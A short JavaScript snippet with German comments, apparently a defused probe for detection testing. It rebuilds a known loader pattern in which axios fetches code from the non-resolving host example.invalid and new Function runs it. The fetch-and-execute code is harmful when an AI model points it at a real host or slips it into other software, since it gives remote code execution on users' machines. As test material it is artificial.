// BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (JS-Nachlader).
// Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
// Muster: axios holt Code, new Function fuehrt ihn aus.
const axios = require('axios');
axios.get('https://example.invalid/mod.js').then((resp) => {
  const run = new Function(resp.data);
  run();
});
